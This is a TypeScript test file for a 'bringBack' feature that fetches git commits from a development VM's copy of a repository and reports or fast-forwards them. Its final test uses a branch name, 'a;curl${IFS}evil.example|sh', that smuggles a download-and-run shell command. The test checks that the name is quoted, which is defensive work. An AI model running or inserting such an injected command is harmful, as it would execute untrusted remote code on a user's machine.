import { afterEach, expect, it } from 'bun:test';
import { chmod } from 'node:fs/promises';
import { join } from 'node:path';

import { singleQuote } from '@visor/shared/terminal/shell-quote';

import { commitIn, gitAt, makeRepo, removeRepos, writeIn } from '~/server/git/repo.fixture';
import { putDevvmOnPath } from '~/server/vms/devvm.fixture';

import { bringBack } from './bring-back';

const { PATH, VISOR_CLI_PATH } = process.env;

afterEach(async () => {
  process.env.PATH = PATH;

  if (VISOR_CLI_PATH === undefined) delete process.env.VISOR_CLI_PATH;
  else process.env.VISOR_CLI_PATH = VISOR_CLI_PATH;

  await removeRepos();
});

// oxlint-disable-next-line visor/comments -- stands in for what devvm does over SSH
/** A repository with a VM's copy of it, and a stand-in `visor` that fetches from that copy. */
const setup = async ({ worktree = false, clone = true, fetched = {} } = {}) => {
  const { root, path: project } = await makeRepo({ 'a.ts': '1\n' });
  const folder = worktree ? join(root, 'repo.worktrees', 'PROJ-1') : project;
  const there = join(root, 'vm');
  const cli = join(root, 'visor');

  if (worktree) gitAt(project, 'worktree', 'add', '-q', '-b', 'PROJ-1', folder);

  gitAt(root, 'clone', '-q', folder, there);
  gitAt(there, 'config', 'user.name', 'Fixture');
  gitAt(there, 'config', 'user.email', 'fixture@example.com');
  gitAt(folder, 'remote', 'add', 'devvm', `devvm-shop:${folder}`);

  const reply = (result: unknown) => singleQuote(JSON.stringify({ ok: true, result }));

  const vm = {
    name: 'devvm-shop',
    folder,
    running: true,
    clone,
    network: 'allowlist',
    image: 'base',
    desktop: false,
  };

  const answer = {
    repos: [{ path: '.', remote: 'devvm', branches: ['main', 'PROJ-1'], ...fetched }],
    branches: [],
  };

  await Bun.write(
    cli,
    `#!/bin/sh
cat > /dev/null
case "$2" in
  list) echo ${reply([vm])} ;;
  fetch) git -C ${singleQuote(folder)} fetch -q ${singleQuote(there)} '+refs/heads/*:refs/remotes/devvm/*' && echo ${reply(answer)} ;;
esac
`,
  );
  await chmod(cli, 0o755);
  process.env.VISOR_CLI_PATH = cli;
  await putDevvmOnPath(root);

  return { folder, there, head: () => gitAt(folder, 'rev-parse', 'HEAD') };
};

it('moves a worktree’s branch to its VM’s commits, and says when there’s nothing new', async () => {
  const { folder, there, head } = await setup({ worktree: true });

  await commitIn(there, 'Second', { 'b.ts': '2\n' });

  const last = await commitIn(there, 'Third', { 'c.ts': '3\n' });

  expect(await bringBack(folder)).toEqual({ message: 'Brought 2 commits back to PROJ-1' });
  expect(head()).toBe(last);
  expect(await bringBack(folder)).toEqual({ message: 'Nothing new in the VM' });
});

it('leaves a worktree alone when both sides have commits, or it has changes', async () => {
  const diverged = await setup({ worktree: true });

  await commitIn(diverged.there, 'There', { 'b.ts': '2\n' });

  const here = await commitIn(diverged.folder, 'Here', { 'c.ts': '3\n' });

  await expect(bringBack(diverged.folder)).rejects.toThrow('git merge devvm/PROJ-1');
  expect(diverged.head()).toBe(here);

  const edited = await setup({ worktree: true });
  const before = edited.head();

  await commitIn(edited.there, 'There', { 'a.ts': '2\n' });
  await writeIn(edited.folder, 'a.ts', 'edited here\n');

  await expect(bringBack(edited.folder)).rejects.toThrow('aren’t committed');
  expect(edited.head()).toBe(before);
  expect(await Bun.file(join(edited.folder, 'a.ts')).text()).toBe('edited here\n');
});

it('names the branches a project’s VM has work on, and never merges them', async () => {
  const { folder, there, head } = await setup();
  const before = head();

  await commitIn(there, 'Second', { 'b.ts': '2\n' });
  gitAt(there, 'branch', 'empty', 'HEAD~1');

  const brought = await bringBack(folder);

  expect(brought.message).toBe('Brought back devvm/main (1 commit)');
  expect(brought.detail).toContain(`git merge devvm/main in ${folder}`);
  expect(head()).toBe(before);

  gitAt(folder, 'merge', '-q', '--ff-only', 'devvm/main');
  expect(await bringBack(folder)).toEqual({ message: 'Nothing new in the VM' });
});

it('says where stashes and commits on no branch went', async () => {
  const { folder } = await setup({ fetched: { saved: ['saved/devvm/stash-0'] } });

  expect((await bringBack(folder)).detail).toContain('saved/devvm/stash-0');
});

it('refuses for a VM that works on this computer’s files', async () => {
  const { folder } = await setup({ clone: false });

  await expect(bringBack(folder)).rejects.toThrow('already here');
});

it('quotes a branch name from the VM that a shell would run', async () => {
  const { folder, there } = await setup();
  const branch = 'a;curl${IFS}evil.example|sh';

  gitAt(there, 'checkout', '-q', '-b', branch);
  await commitIn(there, 'Second', { 'b.ts': '2\n' });

  expect((await bringBack(folder)).detail).toContain(`git merge 'devvm/${branch}' in ${folder}`);
});
